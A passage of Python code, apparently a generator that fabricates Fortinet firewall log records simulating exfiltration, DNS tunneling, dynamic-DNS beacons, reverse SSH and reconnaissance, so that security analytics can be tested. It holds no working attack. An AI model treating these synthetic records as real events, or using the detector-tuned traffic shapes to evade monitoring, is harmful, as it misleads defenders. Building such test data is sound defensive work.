    dst_ip      = rand_ip_from_network(ip_network(dest.get("ip_range", "154.53.224.0/24"), strict=False))
    dst_domain  = dest.get("domain") or random.choice(
        ["gofile.io", "wetransfer.com", "mega.nz", "drive.google.com", "pastebin.com"])

    # (dlp rule/dlpextra, filtertype, filtercat, severity, filename, filetype)
    dlp_hits = forti_conf.get("dlp_rules") or [
        ("Credit-Card-Number", "regex",       "regex", "high",     "cardholder_export.csv", "csv"),
        ("US-SSN",             "regex",       "regex", "high",     "employee_ssn.xlsx",     "xlsx"),
        ("Source-Code",        "file-type",   "file",  "medium",   "app_source.zip",        "zip"),
        ("Confidential-Doc",   "watermark",   "file",  "high",     "Q3_financials.pdf",     "pdf"),
        ("PII-Fingerprint",    "fingerprint", "file",  "critical", "customer_records.xlsx", "xlsx"),
    ]
    rule, filtertype, filtercat, severity, fname, filetype = random.choice(dlp_hits)
    file_size  = random.randint(20_000, 20_000_000)
    sent_bytes = random.randint(file_size // 2, file_size)   # partial upload before block
    session_id = _session_id()
    print(f"    - Fortinet Module simulating: DLP exfil chain ({rule}) from {src_ip}")

    # Log 1: DNS resolution of the exfil destination
    logs = [_dns_precursor(config, src_ip, user, shost, dst_domain, dst_ip)]

    # Log 2: outbound HTTPS upload session — accepted at the network layer (traffic:forward)
    fwd = _base_traffic_fields(
        config, src_ip, shost, user, dst_ip, dst_domain, "6", 443, "accept",
        dst_country=geo["country"], dst_city=geo["city"], dst_region=geo["region"]
    )
    fwd.update({
        "app":               "HTTPS",
        "out":               sent_bytes,
        "in":                random.randint(1000, 10000),
        "FTNTFGTapp":        "HTTPS.Upload",
        "FTNTFGTappid":      40569,
        "FTNTFGTappcat":     "Collaboration",
        "FTNTFGTapprisk":    "elevated",
        "FTNTFGTpolicyid":   forti_conf.get("file_share_policy_id", "10"),
        "FTNTFGTpolicyname": forti_conf.get("file_share_policy_name", "allow-file-sharing"),
        "FTNTFGTdstcountry": geo["country"],
        "FTNTFGTdstcity":    geo["city"],
        "requestClientApplication": random.choice(_BROWSER_UA),
        "externalId":        session_id,
        "msg":               f"Outbound upload {sent_bytes // 1024}KB to {dst_domain}",
    })
    logs.append(_format_fortinet_cef(config, "0000000013", "traffic", "forward", "notice", fwd))

    # Log 3: DLP sensor block on the same session (utm:dlp)
    dlp = _base_traffic_fields(
        config, src_ip, shost, user, dst_ip, dst_domain, "6", 443, "block",
        dst_country=geo["country"], dst_city=geo["city"], dst_region=geo["region"]
    )
    dlp.update({
        "app":                 "HTTPS",
        "act":                 "block",
        "FTNTFGTutmaction":    "blocked",
        "FTNTFGTeventtype":    "dlp",
        "FTNTFGTfilteridx":    str(random.randint(1, 6)),
        "FTNTFGTdlpextra":     rule,
        "FTNTFGTfiltertype":   filtertype,
        "FTNTFGTfiltercat":    filtercat,
        "FTNTFGTseverity":     severity,
        "FTNTFGTepoch":        str(random.randint(1, 999_999_999)),
        "FTNTFGTeventid":      "0",
        "FTNTFGTfiletype":     filetype,
        "fname":               fname,
        "fsize":               file_size,
        "FTNTFGTprofile":      forti_conf.get("dlp_profile", "default-dlp"),
        "FTNTFGTlogdesc":      "DLP sensor detected sensitive data",
        "dhost":               dst_domain,
        "request":             f"https://{dst_domain}/upload/{fname}",
        "FTNTFGThttpmethod":   "POST",
        "requestClientApplication": random.choice(_BROWSER_UA),
        "externalId":          session_id,
        "outcome":             "failed",
        "msg":                 f"DLP rule '{rule}' matched: {fname} blocked",
    })
    logs.append(_format_fortinet_cef(config, "0954024576", "utm", "dlp", "warning", dlp))
    return logs


def _simulate_rare_external_rdp(config, src_ip, user, shost):
    """DNS precursor + rare external RDP — returns list."""
    print(f"    - Fortinet Module simulating: Rare external RDP from {src_ip}")
    forti_conf = _get_config(config)
    dst_ip     = rare_external_ip()   # rare pool, not ambient
    geo        = _ext_geo()
    duration_s = random.randint(30, 1800)
    rdp_domain = f"rdp-{random.randint(10,99)}.{random.choice(['cloud-desktop.net', 'remote-access.biz', 'vdi-host.com'])}"

    logs = [_dns_precursor(config, src_ip, user, shost, rdp_domain, dst_ip)]

    fields = _base_traffic_fields(
        config, src_ip, shost, user, dst_ip, None, "6", 3389, "accept",
        duration_s=duration_s, dst_country=geo["country"],
        dst_city=geo["city"], dst_region=geo["region"]
    )
    fields.update({
        "out":              random.randint(5000, 500000),
        "in":               random.randint(10000, 1000000),
        "FTNTFGTsentpkt":   random.randint(10, 1000),
        "FTNTFGTrcvdpkt":   random.randint(20, 2000),
        "app":              "RDP",
        "FTNTFGTapp":       "RDP",
        "FTNTFGTappid":     16100,
        "FTNTFGTappcat":    "Remote.Access",
        "FTNTFGTapprisk":   "high",
        "msg":              f"Outbound RDP session {src_ip} -> {dst_ip}:3389",
    })
    logs.append(_format_fortinet_cef(config, "0000000013", "traffic", "forward", "warning", fields))
    return logs


def _simulate_smtp_spray(config, src_ip, user, shost):
    """Workstation connecting to 30-50 distinct external SMTP servers.

    Multi-event generator: each event is a traffic:forward accept to a
    different external IP on port 25 or 587. Pattern triggers XSIAM
    Spam Bot Traffic detection.

    Returns list of CEF log strings.
    """
    print(f"    - Fortinet Module simulating: SMTP spray from {src_ip}")
    forti_conf = _get_config(config)
    n_targets  = random.randint(30, 50)
    logs       = []

    for _ in range(n_targets):
        dst_ip   = _random_external_ip()
        geo      = _ext_geo()
        smtp_port = random.choice([25, 587])
        fields = {
            "src":                     src_ip,
            "spt":                     random.randint(49152, 65535),
            "shost":                   shost,
            "suser":                   user,
            "dst":                     dst_ip,
            "dpt":                     smtp_port,
            "proto":                   "6",
            "app":                     "SMTP",
            "act":                     "accept",
            "deviceInboundInterface":  forti_conf.get("interface_lan", "port10"),
            "deviceOutboundInterface": forti_conf.get("interface_wan", "port1"),
            "FTNTFGTpolicyid":         forti_conf.get("default_policy_id", "1"),
            "FTNTFGTpolicyname":       forti_conf.get("default_policy_name", "allow-outbound"),
            "FTNTFGTgroup":            "Domain_Users",
            "FTNTFGTsrccountry":       "Reserved",
            "FTNTFGTdstcountry":       geo["country"],
            "FTNTFGTdstcity":          geo["city"],
            "FTNTFGTdstregion":        geo["region"],
            "FTNTFGTduration":         random.randint(1, 10),
            "out":                     random.randint(500, 5000),
            "in":                      random.randint(200, 2000),
            "FTNTFGTsentpkt":          random.randint(3, 15),
            "FTNTFGTrcvdpkt":          random.randint(2, 10),
            "FTNTFGTosname":           random.choice(_SRC_OS_WINDOWS),
            "FTNTFGTsrcmac":           _random_mac(shost),
            "FTNTFGTservice":          _port_to_service(smtp_port),
            "FTNTFGTlogdesc":          "Forward traffic",
            "FTNTFGTsrcintfrole":      "lan",
            "FTNTFGTdstintfrole":      "wan",
            "externalId":              _session_id(),
            "outcome":                 "success",
            "msg":                     f"SMTP connection to {dst_ip}:{smtp_port}",
        }
        logs.append(_format_fortinet_cef(config, "0000000013", "traffic", "forward", "notice", fields))
    return logs


def _simulate_smtp_large_exfil(config, src_ip, user, shost):
    """DNS precursor + large SMTP exfiltration — returns list."""
    print(f"    - Fortinet Module simulating: SMTP large exfil from {src_ip}")
    dst_ip     = _random_external_ip()
    geo        = _ext_geo()
    sent_mb    = random.randint(100, 500)
    duration_s = random.randint(120, 900)
    mx_domain  = random.choice(["mail-relay.biz", "smtp-out.net", "mx-forward.com"])

    logs = [_dns_precursor(config, src_ip, user, shost, mx_domain, dst_ip)]

    fields = _base_traffic_fields(
        config, src_ip, shost, user, dst_ip, None, "6",
        random.choice([25, 587]), "accept",
        duration_s=duration_s, dst_country=geo["country"],
        dst_city=geo["city"], dst_region=geo["region"]
    )
    fields.update({
        "app":              "SMTP",
        "FTNTFGTapp":       "SMTP",
        "FTNTFGTappid":     15900,
        "FTNTFGTappcat":    "Email",
        "FTNTFGTapprisk":   "medium",
        "out":              sent_mb * 1024 * 1024,
        "in":               random.randint(1000, 10000),
        "msg":              f"Large SMTP transfer {sent_mb}MB to {dst_ip}",
    })
    logs.append(_format_fortinet_cef(config, "0000000013", "traffic", "forward", "warning", fields))
    return logs


def _simulate_ftp_large_exfil(config, src_ip, user, shost):
    """DNS precursor + large FTP exfiltration — returns list."""
    print(f"    - Fortinet Module simulating: FTP large exfil from {src_ip}")
    dst_ip     = _random_external_ip()
    geo        = _ext_geo()
    sent_mb    = random.randint(100, 500)
    duration_s = random.randint(120, 1200)
    ftp_domain = random.choice(["ftp-upload.biz", "file-drop.net", "storage-sync.com"])

    logs = [_dns_precursor(config, src_ip, user, shost, ftp_domain, dst_ip)]

    fields = _base_traffic_fields(
        config, src_ip, shost, user, dst_ip, None, "6", 21, "accept",
        duration_s=duration_s, dst_country=geo["country"],
        dst_city=geo["city"], dst_region=geo["region"]
    )
    fields.update({
        "app":              "FTP",
        "FTNTFGTapp":       "FTP",
        "FTNTFGTappid":     15896,
        "FTNTFGTappcat":    "File.Sharing",
        "FTNTFGTapprisk":   "medium",
        "out":              sent_mb * 1024 * 1024,
        "in":               random.randint(1000, 10000),
        "msg":              f"Large FTP upload {sent_mb}MB to {dst_ip}:21",
    })
    logs.append(_format_fortinet_cef(config, "0000000013", "traffic", "forward", "warning", fields))
    return logs


_ddns_beacon_map: dict = {}   # src_ip -> stable (ddns_hostname, resolved_ip) for DDNS recurrence


def _simulate_ddns_connection(config, src_ip, user, shost):
    """Recurring beacon to a dynamic-DNS domain: one DNS resolution followed by a
    burst of HTTPS callbacks to the SAME DDNS host.

    Uses FortiGuard URL category 88 ("Dynamic DNS") for the webfilter event
    and a traffic:forward accept for the subsequent connections.

    The DDNS hostname and its resolved IP are STICKY PER SOURCE HOST (same idiom as
    _dns_tunnel_target_map above). XSIAM's "Recurring rare domain access to dynamic
    DNS domain" needs one endpoint returning to ONE rare domain repeatedly. Choosing
    a fresh provider x subdomain per call (12 x 10 = 120 combinations) with a random
    source produced scattered single hits — the opposite of recurrence. A
    concentrated replay (1 host -> 1 domain, 45-90 sessions) is the correct shape.
    DO NOT restore per-call randomisation.

    Returns list of CEF log strings.
    """
    print(f"    - Fortinet Module simulating: DDNS beacon from {src_ip}")
    forti_conf = _get_config(config)
    ddns_providers = [
        "duckdns.org",     "no-ip.com",       "dynu.com",
        "afraid.org",      "hopto.org",        "zapto.org",
        "sytes.net",       "ddns.net",         "servebeer.com",
        "myftp.biz",       "myvnc.com",        "redirectme.net",
    ]
    subdomains = [
        "update-service", "cdn-relay", "mail-check", "vpn-gateway",
        "api-health", "sync-node", "cloud-backup", "office-proxy",
        "fw-mgmt", "dns-cache",
    ]
    if src_ip not in _ddns_beacon_map:
        _rnd = random.Random(hash(("ddns", src_ip)) & 0xFFFFFFFF)
        _ddns_beacon_map[src_ip] = (
            f"{_rnd.choice(subdomains)}.{_rnd.choice(ddns_providers)}",
            _random_external_ip(),
        )
    ddns_hostname, resolved_ip = _ddns_beacon_map[src_ip]
    geo           = _ext_geo()
    logs          = []

    # Log 1: DNS query for the DDNS hostname
    dns_fields = {
        "src":              src_ip,
        "spt":              random.randint(49152, 65535),
        "shost":            shost,
        "suser":            user,
        "dst":              forti_conf.get("dns_server", "8.8.8.8"),
        "dpt":              53,
        "proto":            "17",
        "act":              "passthrough",
        "app":              "DNS",
        "FTNTFGTeventtype": "dns-query",
        "FTNTFGTqname":     ddns_hostname,
        "FTNTFGTqtype":     "A",
        "FTNTFGTqclass":    "IN",
        "FTNTFGTipaddr":    resolved_ip,
        "FTNTFGTpolicyid":  forti_conf.get("default_policy_id", "1"),
        "FTNTFGTpolicyname": forti_conf.get("default_policy_name", "allow-outbound"),
        "FTNTFGTgroup":     "Domain_Users",
        "FTNTFGTsrccountry":"Reserved",
        "FTNTFGTdstcountry":"Reserved",
        "FTNTFGTduration":  0,
        "out":              random.randint(50, 100),
        "in":               random.randint(50, 200),
        "FTNTFGTsentpkt":   1,
        "FTNTFGTrcvdpkt":   1,
        "FTNTFGTosname":    random.choice(_SRC_OS_WINDOWS),
        "FTNTFGTsrcmac":    _random_mac(shost),
        "FTNTFGTservice":   "DNS",
        "FTNTFGTlogdesc":   "DNS response",
        "FTNTFGTsrcintfrole": "lan",
        "FTNTFGTdstintfrole": "wan",
        "externalId":       _session_id(),
        "cat":              "88",
        "FTNTFGTcatdesc":   "Dynamic DNS",
        "outcome":          "success",
        "msg":              f"DNS query for DDNS domain {ddns_hostname}",
    }
    logs.append(_format_fortinet_cef(config, "1501054802", "dns", "dns-query", "warning", dns_fields))

    # Logs 2..N: a BURST of HTTPS callbacks to the same resolved IP. One session is a
    # visit; the detector wants recurrence, so emit 8-16 per invocation.
    for _ in range(random.randint(8, 16)):
        conn_fields = _base_traffic_fields(
            config, src_ip, shost, user, resolved_ip, ddns_hostname, "6", 443, "accept",
            duration_s=random.randint(30, 600),
            dst_country=geo["country"], dst_city=geo["city"], dst_region=geo["region"]
        )
        conn_fields.update({
            "app":   "HTTPS",
            "cat":   "88",
            "FTNTFGTcatdesc": "Dynamic DNS",
            "msg":   f"HTTPS connection to DDNS host {ddns_hostname} ({resolved_ip})",
        })
        logs.append(_format_fortinet_cef(config, "0000000013", "traffic", "forward", "warning", conn_fields))
    return logs


# XSIAM-firewall-analytics-aligned threat generators

_dns_tunnel_target_map: dict = {}   # src_ip -> stable (resolver_ip, tunnel_domain) for DNS-tunnel recurrence

_ABNORMAL_VPN_OS = ["Linux", "Kali Linux 2024.2", "Ubuntu 22.04", "Android 13",
                    "macOS (unknown build)", "FreeBSD 14"]


def _get_domain_controllers(config, src_ip=None):
    """DC IPs for LDAP/Kerberos traffic; falls back to synthesized DC addresses. With
    src_ip, a new hire's workstation gets its own site's DCs."""
    forti_conf = _get_config(config)
    dcs = forti_conf.get("domain_controllers") or config.get("domain_controllers")
    dcs = dcs or ["10.0.10.10", "10.0.20.10", "10.1.5.10", "192.168.1.10", "172.16.10.10"]
    return resolver.domain_controllers_for(config, src_ip, dcs) if src_ip else dcs


def _b32_chunk(n):
    """High-entropy base32-ish label of length n (DNS-tunnel encoded data)."""
    return "".join(random.choice("abcdefghijklmnopqrstuvwxyz234567") for _ in range(n))


def _simulate_large_download(config, src_ip, user, shost):
    """DNS precursor + large INBOUND transfer — 'Large Download' volume anomaly.
    Complements Large Upload (this flips the byte direction: huge in / small out)."""
    print(f"    - Fortinet Module simulating: Large download to {src_ip}")
    dests   = config.get("exfiltration_destinations") or [{}]
    dest    = random.choice(dests)
    dst_ip  = rand_ip_from_network(ip_network(dest.get("ip_range", "154.53.224.0/24"), strict=False))
    domain  = dest.get("domain", "bulk-file-host.com")
    geo     = _ext_geo()
    recv_mb = random.randint(500, 4000)

    logs = [_dns_precursor(config, src_ip, user, shost, domain, dst_ip)]
    fields = _base_traffic_fields(
        config, src_ip, shost, user, dst_ip, domain, "6", 443, "accept",
        duration_s=random.randint(300, 2400), dst_country=geo["country"],
        dst_city=geo["city"], dst_region=geo["region"]
    )
    fields.update({
        "app":            "HTTPS",
        "in":             recv_mb * 1024 * 1024,
        "out":            random.randint(20000, 200000),
        "FTNTFGTrcvdpkt": random.randint(80000, 600000),
        "FTNTFGTapp":     "HTTPS.Download",
        "FTNTFGTappid":   40570,
        "FTNTFGTappcat":  "Cloud.Storage",
        "FTNTFGTapprisk": "high",
        "requestClientApplication": random.choice(_BROWSER_UA),
        "msg":            f"Large inbound transfer {recv_mb}MB from {domain}",
    })
    logs.append(_format_fortinet_cef(config, "0000000013", "traffic", "forward", "warning", fields))
    return logs


def _simulate_dns_tunneling(config, src_ip, user, shost):
    """
    High-volume DNS with long, high-entropy encoded labels to one resolver_ip — DNS
    tunneling / data-in-DNS exfil. Distinct from the beacon (recurrence-only): the
    signal here is query VOLUME + qname LENGTH + entropy + TXT/NULL data records.
    Stable resolver_ip+domain per source so the rare destination recurs across runs.
    """
    print(f"    - Fortinet Module simulating: DNS tunneling from {src_ip}")
    forti_conf = _get_config(config)
    domains    = forti_conf.get("dns_tunnel_domains",
                                ["t.exfil-tunnel.net", "dns.data-pipe.io", "ns.tunl-c2.com"])
    target = _dns_tunnel_target_map.get(src_ip)
    if not target:
        target = (_random_external_ip(), random.choice(domains))
        _dns_tunnel_target_map[src_ip] = target
    resolver_ip, tunnel_domain = target
    geo   = random.choice(_EXT_LOCATIONS)
    logs  = []
    for _ in range(random.randint(40, 90)):
        qname = f"{_b32_chunk(random.randint(32, 48))}.{_b32_chunk(random.randint(16, 32))}.{tunnel_domain}"
        qtype = random.choices(["TXT", "NULL", "A", "CNAME"], weights=[45, 25, 20, 10])[0]
        fields = {
            "src":              src_ip,
            "spt":              random.randint(49152, 65535),
            "shost":            shost,
            "suser":            user,
            "dst":              resolver_ip,
            "dpt":              53,
            "proto":            "17",
            "act":              "passthrough",
            "app":              "DNS",
            "FTNTFGTeventtype": "dns-query",
            "FTNTFGTqname":     qname,
            "FTNTFGTqtype":     qtype,
            "FTNTFGTqclass":    "IN",
            "FTNTFGTpolicyid":  forti_conf.get("default_policy_id", "1"),
            "FTNTFGTpolicyname": forti_conf.get("default_policy_name", "allow-outbound"),
            "FTNTFGTsrccountry":"Reserved",
            "FTNTFGTdstcountry": geo["country"],
            "FTNTFGTduration":  0,
            "out":              random.randint(180, 512),   # oversized encoded queries
            "in":               random.randint(200, 4000),  # large TXT/NULL answers
            "FTNTFGTsentpkt":   1,
            "FTNTFGTrcvdpkt":   random.randint(1, 4),
            "FTNTFGTosname":    random.choice(_SRC_OS_WINDOWS),
            "FTNTFGTsrcmac":    _random_mac(shost),
            "FTNTFGTservice":   "DNS",
            "FTNTFGTlogdesc":   "DNS response",
            "FTNTFGTsrcintfrole": "lan",
            "FTNTFGTdstintfrole": "wan",
            "externalId":       _session_id(),
            "outcome":          "success",
            "msg":              f"DNS query for encoded label under {tunnel_domain}",
        }
        logs.append(_format_fortinet_cef(config, "1501054802", "dns", "dns-query", "warning", fields))
    return logs


def _simulate_reverse_ssh_tunnel(config, src_ip, user, shost):
    """
    Internal host establishing outbound SSH (22) to an EXTERNAL IP — reverse SSH
    tunnel / C2 over SSH. Long-lived, high bidirectional volume; a few sessions to
    the SAME external host show persistence.
    """
    # Recurring-access detectors need the SAME host on many days; a random pick among
    # ~500 users almost never repeats. One of a few fixed hosts (session_utils.recurring_host).
    try:
        from modules.session_utils import recurring_host
    except ImportError:
        from session_utils import recurring_host
    _h = recurring_host("fortinet_fortigate:reverse_ssh_tunnel")
    if _h:
        src_ip, user, shost = _h
    print(f"    - Fortinet Module simulating: Reverse SSH tunnel from {src_ip}")
    ext_ip = _beacon_target_map.get(f"revssh::{src_ip}") or rare_external_ip(intel=True)
    _beacon_target_map[f"revssh::{src_ip}"] = ext_ip   # stable rare dest
    geo    = _ext_geo()
    logs   = []
    for _ in range(random.randint(2, 4)):
        fields = _base_traffic_fields(
            config, src_ip, shost, user, ext_ip, None, "6", 22, "accept",
            duration_s=random.randint(1800, 14400), dst_country=geo["country"],
            dst_city=geo["city"], dst_region=geo["region"]
        )
        fields.update({
            "app":            "SSH",
            "FTNTFGTapp":     "SSH",
            "FTNTFGTappid":   15895,
            "FTNTFGTappcat":  "Network.Service",
            "FTNTFGTapprisk": "high",
            "FTNTFGTservice": "SSH",
            "out":            random.randint(5, 80) * 1024 * 1024,
            "in":             random.randint(5, 80) * 1024 * 1024,
            "FTNTFGTsentpkt": random.randint(5000, 60000),
            "FTNTFGTrcvdpkt": random.randint(5000, 60000),
            "msg":            f"Outbound SSH session to external host {ext_ip}",
        })
        logs.append(_format_fortinet_cef(config, "0000000013", "traffic", "forward", "warning", fields))
    return logs


def _simulate_ldap_recon(config, src_ip, user, shost):
    """
    One host querying MANY domain controllers on LDAP 389/636 in a short window —
    AD reconnaissance (breadth + volume is the signal).
    """
    print(f"    - Fortinet Module simulating: LDAP reconnaissance from {src_ip}")
    forti_conf = _get_config(config)
    lan_iface  = forti_conf.get("interface_lan", "port10")
    logs = []
    for dc in _get_domain_controllers(config):
        for _ in range(random.randint(3, 6)):
            port = random.choice([389, 389, 636])
            fields = _base_traffic_fields(
                config, src_ip, shost, user, dc, None, "6", port, "accept",
                duration_s=random.randint(1, 30), src_country="Reserved", dst_country="Reserved"
            )
            fields.update({
                "app":            "LDAP" if port == 389 else "LDAPS",
                "FTNTFGTapp":     "LDAP",
                "FTNTFGTappid":   16072,
                "FTNTFGTappcat":  "Network.Service",
                "FTNTFGTapprisk": "elevated",
                "FTNTFGTservice": "LDAP" if port == 389 else "LDAPS",
                "deviceInboundInterface":  lan_iface,
                "deviceOutboundInterface": lan_iface,
                "FTNTFGTdstintfrole": "lan",
                "out":            random.randint(2000, 40000),    # large search requests
                "in":             random.randint(20000, 400000),  # bulk directory results
                "msg":            f"LDAP query to domain controller {dc}",
            })
            logs.append(_format_fortinet_cef(config, "0000000013", "traffic", "forward", "notice", fields))
    return logs


def _simulate_vpn_abnormal_os(config, session_context=None):
    """
    Successful VPN login whose client OS differs from the user's normal device OS —
    'VPN access with an abnormal operating system'.
    """
    print("    - Fortinet Module simulating: VPN login with abnormal OS")
    forti_conf = _get_config(config)
    gw_ip = forti_conf.get("vpn_gateway_ip", "203.0.113.20")
    if session_context:
        user_info = get_random_user(session_context, preferred_device_type="workstation")
        user = user_info["username"] if user_info else "jsmith"
    else:
        user = random.choice(["jsmith", "bjones", "mwilliams"])
    # From the user's OWN home IP, labelled with its real country (2026-09-17). This
    # previously used a random ambient IP and a random _ext_geo() country, so the login
    # was anomalous in location as well as OS; the detector should see ONLY the OS.
    ext_ip      = stable_vpn_ip(user, config)
    abnormal_os = random.choice(_ABNORMAL_VPN_OS)
    assign      = f"10.212.134.{random.randint(100, 200)}"
    fields = {
        "src": ext_ip, "dst": gw_ip, "dpt": 443, "proto": "6",
        "suser": user, "FTNTFGTxauthuser": user, "FTNTFGTxauthgroup": "VPN_Users",
        "FTNTFGTtunneltype": "ssl-vpn", "FTNTFGTvpntunnel": "SSL-VPN-Tunnel",
        "FTNTFGTremotegw": ext_ip,
        "FTNTFGTsrccountry": ip_country(ext_ip, config)[1] or "Reserved",
        "FTNTFGTosname": abnormal_os, "FTNTFGTosversion": abnormal_os,
        "FTNTFGTduration": 0, "FTNTFGTeventtime": int(time.time() * 1_000_000_000),
        "act": "tunnel-up", "outcome": "success",
        "FTNTFGTlogdesc": "SSL VPN tunnel up",
        "FTNTFGTtunnelid": random.randint(100000, 999999),
        "FTNTFGTtunnelip": assign, "FTNTFGTassignip": assign,
        "externalId": _session_id(),
        "msg": f"SSL VPN tunnel established for user {user} from {abnormal_os} client",
    }
    return [_format_fortinet_cef(config, "0101039424", "event", "vpn", "notice", fields)]


def _simulate_external_port_scan(config, attacker_ip=None):
    """
    External attacker IP scanning many ports on ONE internal host (inbound via WAN),
    denied by policy — external-facing port scan (complements the internal port_scan).
    A scenario pins attacker_ip so the scan joins its later steps.
    """
    ext_ip = attacker_ip or _random_external_ip()
    print(f"    - Fortinet Module simulating: External port scan from {ext_ip}")
    forti_conf = _get_config(config)
    wan_iface  = forti_conf.get("interface_wan", "port1")
    dst_ip     = random.choice(config.get("internal_servers", ["172.16.200.55"]))
    geo        = _ext_geo()
    ports      = random.sample(range(1, 10000), k=random.randint(40, 100))
    logs = []
    for port in ports:
        fields = {
            "src":                      ext_ip,
            "spt":                      random.randint(1024, 65535),
            "dst":                      dst_ip,
            # No resolved hostname for an IPS target — omit rather than echo the IP
        # (see the dhost note in _base_traffic_fields).
        "dhost":                    None,
            "dpt":                      port,
            "proto":                    "6",
            "act":                      "deny",
            "app":                      "UNKNOWN",
            "deviceInboundInterface":   wan_iface,
            "deviceOutboundInterface":  forti_conf.get("interface_lan", "port10"),
            "FTNTFGTpolicyid":          "0",
            "FTNTFGTpolicyname":        "implicit-deny",
            "FTNTFGTsrccountry":        geo["country"],
            "FTNTFGTdstcountry":        "Reserved",
            "FTNTFGTduration":          0,
            "out":                      0,
            "in":                       0,
            "FTNTFGTsentpkt":           1,
            "FTNTFGTrcvdpkt":           0,
            "FTNTFGTservice":           _port_to_service(port),
            "FTNTFGTlogdesc":           "Forward traffic denied",
            "FTNTFGTsrcintfrole":       "wan",
            "FTNTFGTdstintfrole":       "lan",
            "externalId":               _session_id(),
            "outcome":                  "failed",
            "reason":                   "no-policy-match",
            "msg":                      f"Denied inbound scan to port {port}",
        }
        logs.append(_format_fortinet_cef(config, "0000000013", "traffic", "forward", "warning", fields))
    return logs


def _generate_ldap_kerberos_benign(config, src_ip, user, shost):
    """Normal AD auth: workstation -> its DC on LDAP/Kerberos/SMB. Baseline traffic
    so LDAP recon and AD anomalies stand out. Returns a single log string."""
    forti_conf = _get_config(config)
    dc        = random.choice(_get_domain_controllers(config, src_ip))
    lan_iface = forti_conf.get("interface_lan", "port10")
    port      = random.choice([389, 389, 636, 88, 88, 445])
    svc       = {389: "LDAP", 636: "LDAPS", 88: "Kerberos", 445: "SMB"}[port]
    fields = _base_traffic_fields(
        config, src_ip, shost, user, dc, None, "6", port, "accept",
        duration_s=random.randint(1, 20), src_country="Reserved", dst_country="Reserved"
    )
    fields.update({
        "app":            svc,
        "FTNTFGTservice": svc,
        "deviceInboundInterface":  lan_iface,
        "deviceOutboundInterface": lan_iface,
        "FTNTFGTdstintfrole": "lan",
        "out":            random.randint(500, 4000),
        "in":             random.randint(1000, 20000),
        "msg":            f"{svc} to domain controller {dc}",
    })
    return _format_fortinet_cef(config, "0000000013", "traffic", "forward", "notice", fields)


# Threat log dispatcher

def _generate_threat_log(config, session_context=None, forced_event=None, attacker_ip=None):
    """
    Dispatches a threat event based on event_mix.threat weights or hardcoded defaults.
    Multi-event generators (port_scan, auth_brute_force, etc.) return lists.
    If forced_event is given, that specific event is generated instead of a random pick.
    Returns (log_or_list, display_name).
    """
    forti_conf = _get_config(config)

    if forced_event:
        chosen = _DISPLAY_TO_EVENT.get(forced_event,
                 _DISPLAY_TO_EVENT.get(forced_event.lower(), forced_event.lower()))
    else:
        event_mix  = forti_conf.get("event_mix", {})
        threat_cfg = event_mix.get("threat", [])

        if threat_cfg:
            events  = [e["event"]  for e in threat_cfg]
            weights = [e["weight"] for e in threat_cfg]
        else:  # Fallback: use module-level defaults
            events  = [e["event"]  for e in _DEFAULT_THREAT_EVENTS]
            weights = [e["weight"] for e in _DEFAULT_THREAT_EVENTS]

        chosen = random.choices(events, weights=weights, k=1)[0]

    display_name = _EVENT_DISPLAY_NAMES.get(chosen, chosen)

    # --- Multi-event generators — return (list, display_name) ---
    if chosen == "port_scan":
        user_info = get_random_user(session_context, preferred_device_type="workstation") if session_context else None
        if user_info:
            return (_simulate_port_scan(config, user_info["ip"], user_info["username"], user_info.get("hostname")), display_name)
        return (_simulate_port_scan(config, "192.168.1.100", "unknown", None), display_name)

    if chosen == "auth_brute_force":
        return (_simulate_auth_brute_force(config), display_name)

    if chosen == "vpn_brute_force":
        return (_simulate_vpn_brute_force(config, session_context), display_name)

    if chosen == "vpn_password_spray":
        return (_simulate_vpn_password_spray(config, session_context), display_name)

    if chosen == "vpn_impossible_travel":
        return (_simulate_vpn_impossible_travel(config, session_context), display_name)

    if chosen == "vpn_tor_login":
        return (_simulate_vpn_tor_login(config, session_context), display_name)
    if chosen == "vpn_new_country_login":
        return (_simulate_vpn_new_country_login(config, session_context), display_name)

    if chosen == "lateral_movement":
        user_info = get_random_user(session_context, preferred_device_type="workstation") if session_context else None
        if user_info:
            return (_simulate_lateral_movement(config, user_info["ip"], user_info["username"],
                                              user_info.get("hostname")), display_name)
        src = random.choice(config.get("internal_servers", ["192.168.1.100"]))
        return (_simulate_lateral_movement(config, src, "unknown", None), display_name)

    if chosen == "dns_c2_beacon":
        user_info = get_random_user(session_context, preferred_device_type="workstation") if session_context else None
        if user_info:
            return (_simulate_dns_c2_beacon(config, user_info["ip"], user_info["username"], user_info.get("hostname")), display_name)
        return (_simulate_dns_c2_beacon(config, "192.168.1.100", "unknown", None), display_name)

    if chosen == "smb_new_host_lateral":
        user_info = get_random_user(session_context, preferred_device_type="workstation") if session_context else None
        if user_info:
            return (_simulate_smb_new_host_lateral(config, user_info["ip"], user_info["username"],
                                                   user_info.get("hostname"), session_context), display_name)
        return (_simulate_smb_new_host_lateral(config, "192.168.1.100", "unknown", None), display_name)

    if chosen == "smb_share_enumeration":
        user_info = get_random_user(session_context, preferred_device_type="workstation") if session_context else None
        if user_info:
            return (_simulate_smb_share_enumeration(config, user_info["ip"], user_info["username"],
                                                    user_info.get("hostname")), display_name)
        return (_simulate_smb_share_enumeration(config, "192.168.1.100", "unknown", None), display_name)

    if chosen == "smtp_spray":
        user_info = get_random_user(session_context, preferred_device_type="workstation") if session_context else None
        if user_info:
            return (_simulate_smtp_spray(config, user_info["ip"], user_info["username"],
                                          user_info.get("hostname")), display_name)
        return (_simulate_smtp_spray(config, "192.168.1.100", "unknown", None), display_name)

    if chosen == "ddns_connection":
        user_info = get_random_user(session_context, preferred_device_type="workstation") if session_context else None
        if user_info:
            return (_simulate_ddns_connection(config, user_info["ip"], user_info["username"],
                                              user_info.get("hostname")), display_name)
        return (_simulate_ddns_connection(config, "192.168.1.100", "unknown", None), display_name)

    if chosen == "dns_tunneling":
        user_info = get_random_user(session_context, preferred_device_type="workstation") if session_context else None
        if user_info:
            return (_simulate_dns_tunneling(config, user_info["ip"], user_info["username"], user_info.get("hostname")), display_name)
        return (_simulate_dns_tunneling(config, "192.168.1.100", "unknown", None), display_name)

    if chosen == "ldap_recon":
        user_info = get_random_user(session_context, preferred_device_type="workstation") if session_context else None
        if user_info:
            return (_simulate_ldap_recon(config, user_info["ip"], user_info["username"], user_info.get("hostname")), display_name)
        return (_simulate_ldap_recon(config, "192.168.1.100", "unknown", None), display_name)

    if chosen == "vpn_abnormal_os":
        return (_simulate_vpn_abnormal_os(config, session_context), display_name)

    if chosen == "external_port_scan":
        return (_simulate_external_port_scan(config, attacker_ip), display_name)

    if chosen == "new_admin_behavior":
